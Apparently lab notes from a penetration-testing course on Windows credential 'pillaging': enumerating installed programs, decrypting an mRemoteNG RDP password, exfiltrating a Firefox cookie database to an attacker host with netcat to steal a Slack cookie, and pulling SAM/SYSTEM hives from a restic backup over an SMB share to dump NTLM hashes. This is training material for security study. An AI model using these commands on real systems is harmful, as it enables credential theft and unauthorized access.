#### Identifying Common Applications


```bash
C:\Users\Peter>dir "C:\Program Files"
 Volume in drive C has no label.
 Volume Serial Number is 7871-75EA

 Directory of C:\Program Files

09/23/2022  07:54 AM    <DIR>          .
09/23/2022  07:54 AM    <DIR>          ..
08/03/2022  08:35 AM    <DIR>          Common Files
07/25/2022  11:51 AM    <DIR>          CUAssistant
08/09/2022  12:14 PM    <DIR>          DB Browser for SQLite
07/28/2022  08:40 AM    <DIR>          Google
12/07/2019  02:51 AM    <DIR>          Internet Explorer
08/17/2022  08:56 AM    <DIR>          Microsoft
12/07/2019  02:14 AM    <DIR>          ModifiableWindowsApps
09/23/2022  08:14 AM    <DIR>          Mozilla Firefox
07/25/2022  04:58 AM    <DIR>          PackageManagement
08/04/2022  04:44 AM    <DIR>          rempl
07/21/2022  09:06 AM    <DIR>          Slack
10/06/2021  05:11 PM    <DIR>          VMware
08/08/2022  12:37 PM    <DIR>          Windows Defender
04/09/2021  06:53 AM    <DIR>          Windows Defender Advanced Threat Protection
08/03/2022  08:34 AM    <DIR>          Windows Mail
04/09/2021  06:53 AM    <DIR>          Windows Media Player
12/07/2019  02:54 AM    <DIR>          Windows Multimedia Platform
12/07/2019  02:50 AM    <DIR>          Windows NT
04/09/2021  06:53 AM    <DIR>          Windows Photo Viewer
12/07/2019  02:54 AM    <DIR>          Windows Portable Devices
12/07/2019  02:31 AM    <DIR>          Windows Security
12/07/2019  02:31 AM    <DIR>          WindowsPowerShell

```

An alternative is to use PowerShell and read the Windows registry to collect more granular information about installed programs.

#### Get Installed Programs via PowerShell & Registry Keys

```bash
PS C:\Users\Peter> $INSTALLED = Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* |  Select-Object DisplayName, DisplayVersion, InstallLocation
PS C:\Users\Peter> $INSTALLED += Get-ItemProperty HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion, InstallLocation
PS C:\Users\Peter> $INSTALLED | ?{ $_.DisplayName -ne $null } | sort-object -Property DisplayName -Unique | Format-Table -AutoSize

DisplayName                                                        DisplayVersion  InstallLocation
-----------                                                        --------------  ---------------
DB Browser for SQLite                                              3.12.2          C:\Program Files\DB Browser for S...
Google Chrome                                                      105.0.5195.127  C:\Program Files\Google\Chrome\Ap...
Microsoft Edge                                                     105.0.1343.42   C:\Program Files (x86)\Microsoft\...
Microsoft Edge Update                                              1.3.167.21
Microsoft Edge WebView2 Runtime                                    105.0.1343.42   C:\Program Files (x86)\Microsoft\...
Microsoft Visual C++ 2015-2019 Redistributable (x64) - 14.28.29325 14.28.29325.2
Microsoft Visual C++ 2015-2019 Redistributable (x86) - 14.24.28127 14.24.28127.4
Microsoft Visual C++ 2019 X64 Additional Runtime - 14.28.29325     14.28.29325
Microsoft Visual C++ 2019 X64 Minimum Runtime - 14.28.29325        14.28.29325
Microsoft Visual C++ 2019 X86 Additional Runtime - 14.24.28127     14.24.28127
Microsoft Visual C++ 2019 X86 Minimum Runtime - 14.24.28127        14.24.28127
Mozilla Firefox (x64 en-US)                                        105.0.1         C:\Program Files\Mozilla Firefox
Mozilla Maintenance Service                                        103.0.2
mRemoteNG                                                          1.76.20.24615   C:\Program Files (x86)\mRemoteNG\
Slack (Machine - MSI)                                              4.27.154.0
Slack (Machine)                                                    4.27.154
Update for Windows 10 for x64-based Systems (KB4023057)            2.67.0.0
Update for Windows 10 for x64-based Systems (KB4480730)            2.55.0.0
VMware Tools                                                       11.1.1.16303738 C:\Program Files\VMware\VMware To...
XAMPP                                                              8.1.6-0         C:\xampp
```

We can see the `mRemoteNG` software is installed on the system. [mRemoteNG](https://mremoteng.org/) is a tool used to manage and connect to remote systems using VNC, RDP, SSH, and similar protocols. Let's take a look at `mRemoteNG`.


#### mRemoteNG Configuration File - confCons.xml

```output
 type  'C:\Users\Peter\AppData\Roaming\mRemoteNG\confCons.xml'
<?xml version="1.0" encoding="utf-8"?>
<mrng:Connections xmlns:mrng="http://mremoteng.org" Name="Connections" Export="false" EncryptionEngine="AES" BlockCipherMode="GCM" KdfIterations="1000" FullFileEncryption="false" Protected="AllGNAWw3JJdXFuMG06ssHKpMbWw7AHXKWZVidfNIu5LNVm2nzroKSKtYYfsK66/itwh95OaYLtEX8NA7xy7IMwr" ConfVersion="2.6">
    <Node Name="Grace_Local_Acct" Type="Connection" Descr="Grace Account" Icon="mRemoteNG" Panel="General" Id="88291c0c-b6b0-4f2d-b180-81d3b50485a4" Username="grace" Domain="PILLAGING-WIN01" Password="s1LN9UqWy2QFv2aKvGF42YRfFvp0bytu04yyCuVQiI12MQvkYT3XcOxWaLTz0aSNjRjr3Rilf6Xb4XQ=" Hostname="localhost" Protocol="RDP" PuttySession="Default Settings" Port="3389" ConnectToConsole="false" UseCredSsp="true" RenderingEngine="IE" ICAEncryptionStrength="EncrBasic" RDPAuthenticationLevel="NoAuth" RDPMinutesToIdleTimeout="0" RDPAlertIdleTimeout="false" LoadBalanceInfo="" Colors="Colors16Bit" Resolution="FitToWindow" AutomaticResize="true" DisplayWallpaper="false" DisplayThemes="false" EnableFontSmoothing="false" EnableDesktopComposition="false" CacheBitmaps="false" RedirectDiskDrives="false" RedirectPorts="false" RedirectPrinters="false" RedirectSmartCards="false" RedirectSound="DoNotPlay" SoundQuality="Dynamic" RedirectKeys="false" Connected="false" PreExtApp="" PostExtApp="" MacAddress="" UserField="" ExtApp="" VNCCompression="CompNone" VNCEncoding="EncHextile" VNCAuthMode="AuthVNC" VNCProxyType="ProxyNone" VNCProxyIP="" VNCProxyPort="0" VNCProxyUsername="" VNCProxyPassword="" VNCColors="ColNormal" VNCSmartSizeMode="SmartSAspect" VNCViewOnly="false" RDGatewayUsageMethod="Never" RDGatewayHostname="" RDGatewayUseConnectionCredentials="Yes" RDGatewayUsername="" RDGatewayPassword="" RDGatewayDomain="" InheritCacheBitmaps="false" InheritColors="false" InheritDescription="false" InheritDisplayThemes="false" InheritDisplayWallpaper="false" InheritEnableFontSmoothing="false" InheritEnableDesktopComposition="false" InheritDomain="false" InheritIcon="false" InheritPanel="false" InheritPassword="false" InheritPort="false" InheritProtocol="false" InheritPuttySession="false" InheritRedirectDiskDrives="false" InheritRedirectKeys="false" InheritRedirectPorts="false" InheritRedirectPrinters="false" InheritRedirectSmartCards="false" InheritRedirectSound="false" InheritSoundQuality="false" InheritResolution="false" InheritAutomaticResize="false" InheritUseConsoleSession="false" InheritUseCredSsp="false" InheritRenderingEngine="false" InheritUsername="false" InheritICAEncryptionStrength="false" InheritRDPAuthenticationLevel="false" InheritRDPMinutesToIdleTimeout="false" InheritRDPAlertIdleTimeout="false" InheritLoadBalanceInfo="false" InheritPreExtApp="false" InheritPostExtApp="false" InheritMacAddress="false" InheritUserField="false" InheritExtApp="false" InheritVNCCompression="false" InheritVNCEncoding="false" InheritVNCAuthMode="false" InheritVNCProxyType="false" InheritVNCProxyIP="false" InheritVNCProxyPort="false" InheritVNCProxyUsername="false" InheritVNCProxyPassword="false" InheritVNCColors="false" InheritVNCSmartSizeMode="false" InheritVNCViewOnly="false" InheritRDGatewayUsageMethod="false" InheritRDGatewayHostname="false" InheritRDGatewayUseConnectionCredentials="false" InheritRDGatewayUsername="false" InheritRDGatewayPassword="false" InheritRDGatewayDomain="false" 

```

This XML document contains a root element called `Connections` with the information about the encryption used for the credentials and the attribute `Protected`, which corresponds to the master password used to encrypt the document. We can use this string to attempt to crack the master password. We will find some elements named `Node` within the root element. Those nodes contain details about the remote system, such as username, domain, hostname, protocol, and password. All fields are plaintext except the password, which is encrypted with the master password.

As mentioned previously, if the user didn't set a custom master password, we can use the script [mRemoteNG-Decrypt](https://github.com/haseebT/mRemoteNG-Decrypt) to decrypt the password. We need to copy the attribute `Password` content and use it with the option `-s`. If there's a master password and we know it, we can then use the option `-p` with the custom master password to also decrypt the password.

```bash
python3 mremoteng_decrypt.py -s "s1LN9UqWy2QFv2aKvGF42YRfFvp0bytu04yyCuVQiI12MQvkYT3XcOxWaLTz0aSNjRjr3Rilf6Xb4XQ="                                                                       
Password: Princess01!
```

```bash
PS C:\htb> copy $env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite .
```

We can copy the file to our machine and use the Python script [cookieextractor.py](https://raw.githubusercontent.com/juliourena/plaintext/master/Scripts/cookieextractor.py) to extract cookies from the Firefox cookies.SQLite database.

from victim machine
```bash
PS C:\Users\Grace> cmd.exe /c "nc64.exe 10.10.14.160 4444 < cookies.sqlite"
```

from attacker machine

```bash
nc -lvp 4444 > cookies.sqlite

listening on [any] 4444 ...
10.129.40.63: inverse host lookup failed: Unknown host
connect to [10.10.14.160] from (UNKNOWN) [10.129.40.63] 49678
```

now we want

```bash
 python3 cookieextractor.py --dbpath "cookies.sqlite" --host slack --cookie d 

(10, '', 'd', 'xoxd-VGhpcyBpcyBhIGNvb2tpZSB0byBzaW11bGF0ZSBhY2Nlc3MgdG8gU2xhY2ssIHN0ZWFsaW5nIGEgY29va2llIGZyb20gYSBicm93c2VyLg==', '.api.slacktestapp.com', '/', 7975292868, 1663945037085000, 1663945037085002, 0, 0, 0, 1, 0, 2)

```


```bash
PS C:\Users\jeff> $env:RESTIC_PASSWORD = `Superbackup!'
PS C:\Users\jeff> restic.exe -r E:\restic\ restore b2f5caa0 --target C:\users\jeff\restore
repository 2e40703c opened successfully, password is correct
restoring <Snapshot b2f5caa0 of [C:\Windows\System32\config] at 2022-08-17 11:43:56.2484457 -0700 PDT by PILLAGING-WIN01\Administrator@PILLAGING-WIN01> to C:\users\jeff\restore
```
on attacker machine
```bash
mkdir -p /tmp/smbshare
chmod 777 /tmp/smbshare
 sudo impacket-smbserver share /tmp/smbshare -smb2support
```

on victim machine

```bash
copy C:\Users\jeff\Downloads\SAM \\10.10.14.160\share\SAM
copy C:\Users\jeff\Downloads\SYSTEM \\10.10.14.160\share\SYSTEM
```

now lets check on victim machine
```bash
ls /tmp/smbshare/

SAM  SYSTEM
```

so lets dump the  creditional

```bash
secretsdump.py -sam /tmp/smbshare/SAM -system /tmp/smbshare/SYSTEM LOCAL

Impacket v0.13.0.dev0+20250528.4535.5b338613 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x9828e7264dd454a4cae19b10e003858e
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bac9dc5b7b4bec1d83e0e9c04b477f26:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:2525a827e7ca4bb2504d25a70e4d1292:::
jeff:1004:aad3b435b51404eeaad3b435b51404ee:91b2e2ed6cd72ed531635c1b58eabe19:::
Grace:1005:aad3b435b51404eeaad3b435b51404ee:2abc09f151d5e95fb8805e265268e6c3:::
Peter:1006:aad3b435b51404eeaad3b435b51404ee:8160b16dddc064509c4ccf530c7dfaa0:::
[*] Cleaning up... 

```







